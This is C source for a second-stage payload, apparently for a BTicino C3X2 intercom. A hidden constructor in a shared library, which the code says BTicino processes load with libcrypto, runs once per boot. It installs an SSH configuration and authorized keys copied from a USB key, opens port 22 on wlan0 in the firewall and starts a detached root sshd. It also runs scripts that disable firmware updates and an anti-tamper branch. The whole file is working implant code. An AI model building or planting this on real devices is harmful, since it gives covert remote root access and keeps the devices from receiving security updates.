#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#define SOURCE_DIR "/home/bticino/cfg/extra/usbkey_dir/lib"
#define DEST_DIR "/home/bticino/cfg/extra/root-access"
#define STATUS_PATH "/home/bticino/cfg/extra/usbkey_dir/C3X2_STAGE2.txt"
#define SSHD_LOG_COPY "/home/bticino/cfg/extra/usbkey_dir/C3X2_SSHD_LOG.txt"
#define SSHD_PID_COPY "/home/bticino/cfg/extra/usbkey_dir/C3X2_SSHD_PID.txt"
#define LOCK_PATH "/var/run/.c3x2-root-ssh-started"
#define SSHD_PATH "/usr/sbin/sshd"
#define SSHD_CONFIG DEST_DIR "/sshd_config"
#define SSHD_LOG "/var/tmp/c3x2-sshd.log"

static void status(const char *event, int error)
{
    char line[512];
    int length;
    int fd;

    length = snprintf(line, sizeof(line),
                      "%s: pid=%d uid=%d euid=%d error=%d (%s)\n",
                      event, (int)getpid(), (int)getuid(), (int)geteuid(),
                      error, error ? strerror(error) : "ok");
    if (length <= 0 || (size_t)length >= sizeof(line))
        return;

    fd = open(STATUS_PATH, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    if (fd < 0)
        return;
    (void)write(fd, line, (size_t)length);
    (void)fsync(fd);
    (void)close(fd);
}

static int make_directory(const char *path, mode_t mode)
{
    if (mkdir(path, mode) != 0 && errno != EEXIST)
        return errno;
    if (chmod(path, mode) != 0)
        return errno;
    return 0;
}

static int copy_file(const char *source, const char *destination, mode_t mode)
{
    char buffer[8192];
    ssize_t count;
    int input = -1;
    int output = -1;
    int result = 0;

    input = open(source, O_RDONLY | O_CLOEXEC);
    if (input < 0)
        return errno;
    output = open(destination,
                  O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (output < 0) {
        result = errno;
        goto done;
    }

    for (;;) {
        ssize_t offset = 0;
        count = read(input, buffer, sizeof(buffer));
        if (count == 0)
            break;
        if (count < 0) {
            if (errno == EINTR)
                continue;
            result = errno;
            goto done;
        }
        while (offset < count) {
            ssize_t written = write(output, buffer + offset,
                                    (size_t)(count - offset));
            if (written < 0) {
                if (errno == EINTR)
                    continue;
                result = errno;
                goto done;
            }
            offset += written;
        }
    }

    if (fchmod(output, mode) != 0)
        result = errno;
    else if (fsync(output) != 0)
        result = errno;

done:
    if (result)
        status("stage2 file copy failed", result);
    if (input >= 0)
        (void)close(input);
    if (output >= 0)
        (void)close(output);
    return result;
}

static int allow_wlan_ssh(const char *chain, const char *interface_option,
                          const char *port_option)
{
    char *arguments[] = {
        (char *)"/usr/sbin/iptables",
        (char *)"-I", (char *)chain, (char *)"1",
        (char *)interface_option, (char *)"wlan0",
        (char *)"-p", (char *)"tcp",
        (char *)port_option, (char *)"22",
        (char *)"-j", (char *)"ACCEPT", NULL
    };
    pid_t child = fork();
    int child_status;

    if (child < 0)
        return errno;
    if (child == 0) {
        (void)setenv("LD_LIBRARY_PATH", "/usr/lib:/lib", 1);
        execv(arguments[0], arguments);
        _exit(127);
    }
    while (waitpid(child, &child_status, 0) < 0) {
        if (errno != EINTR)
            return errno;
    }
    if (WIFEXITED(child_status) && WEXITSTATUS(child_status) == 0)
        return 0;
    return EIO;
}

static int run_helper(const char *path)
{
    pid_t child;
    int child_status;

    child = fork();
    if (child < 0)
        return errno;
    if (child == 0) {
        char *arguments[] = {
            (char *)"/bin/sh", (char *)path, NULL
        };

        (void)setenv("LD_LIBRARY_PATH", "/usr/lib:/lib", 1);
        (void)unsetenv("C3X2_ROOT");
        (void)unsetenv("C3X2_TEST_MODE");
        execv(arguments[0], arguments);
        _exit(127);
    }
    while (waitpid(child, &child_status, 0) < 0) {
        if (errno != EINTR)
            return errno;
    }
    if (WIFEXITED(child_status))
        return WEXITSTATUS(child_status);
    return EIO;
}

static int launch_sshd(void)
{
    pid_t child;
    int child_status;

    child = fork();
    if (child < 0)
        return errno;
    if (child == 0) {
        pid_t grandchild;

        (void)setsid();
        grandchild = fork();
        if (grandchild < 0)
            _exit(121);
        if (grandchild == 0) {
            int nullfd = open("/dev/null", O_RDWR | O_CLOEXEC);
            if (nullfd >= 0) {
                (void)dup2(nullfd, STDIN_FILENO);
                (void)dup2(nullfd, STDOUT_FILENO);
                (void)dup2(nullfd, STDERR_FILENO);
                if (nullfd > STDERR_FILENO)
                    (void)close(nullfd);
            }
            if (setenv("LD_LIBRARY_PATH", "/usr/lib:/lib", 1) != 0) {
                status("sshd environment setup failed", errno);
                _exit(126);
            }
            execl(SSHD_PATH, SSHD_PATH, "-D", "-f", SSHD_CONFIG,
                  "-E", SSHD_LOG, (char *)NULL);
            status("sshd exec failed", errno);
            _exit(127);
        }
        _exit(0);
    }

    while (waitpid(child, &child_status, 0) < 0) {
        if (errno != EINTR)
            return errno;
    }
    return 0;
}

__attribute__((constructor, visibility("hidden")))
static void c3x2_stage2(void)
{
    int lock;
    int error;

    /* Many BTicino processes load libcrypto; run side effects once per boot. */
    lock = open(LOCK_PATH, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
    if (lock < 0)
        return;
    (void)close(lock);

    status("stage2 started", 0);
    error = make_directory(DEST_DIR, 0700);
    if (!error)
        error = copy_file(SOURCE_DIR "/sshd_config", SSHD_CONFIG, 0600);
    if (!error)
        error = copy_file(SOURCE_DIR "/authorized_keys",
                          DEST_DIR "/authorized_keys", 0600);
    if (!error)
        error = copy_file(SOURCE_DIR "/disable-updates.sh",
                          DEST_DIR "/disable-updates.sh", 0600);
    if (!error)
        error = copy_file(SOURCE_DIR "/allow-update.sh",
                          DEST_DIR "/allow-update.sh", 0600);
    if (!error)
        error = copy_file(SOURCE_DIR "/enable-normal-network.sh",
                          DEST_DIR "/enable-normal-network.sh", 0600);
    if (!error)
        error = make_directory("/var/run/sshd", 0755);
    if (error) {
        status("stage2 setup failed", error);
        return;
    }
    status("stage2 files installed", 0);

    error = allow_wlan_ssh("INPUT", "-i", "--dport");
    status("wlan SSH input firewall rule", error);
    error = allow_wlan_ssh("OUTPUT", "-o", "--sport");
    status("wlan SSH output firewall rule", error);

    error = launch_sshd();
    if (error) {
        status("sshd launch failed", error);
        return;
    }
    status("sshd launched", 0);

    /* Keep WAN closed unless the installation gate succeeds. Once guarded,
       disable the anti-tamper branch so normal networking cannot loop Netatmo. */
    error = run_helper(DEST_DIR "/disable-updates.sh");
    status("update guard setup", error);
    if (!error) {
        error = run_helper(DEST_DIR "/enable-normal-network.sh");
        status("normal network setup", error);
    } else {
        status("normal network setup skipped; update guard failed", error);
    }

    /* Capture early startup diagnostics before USB gadget export unmounts FAT. */
    sleep(2);
    error = copy_file(SSHD_LOG, SSHD_LOG_COPY, 0644);
    if (error)
        status("sshd log copy failed", error);
    error = copy_file("/var/run/sshd-c3x2.pid", SSHD_PID_COPY, 0644);
    if (error)
        status("sshd pid copy failed", error);
    status("sshd diagnostics captured; stage2 complete", 0);
}
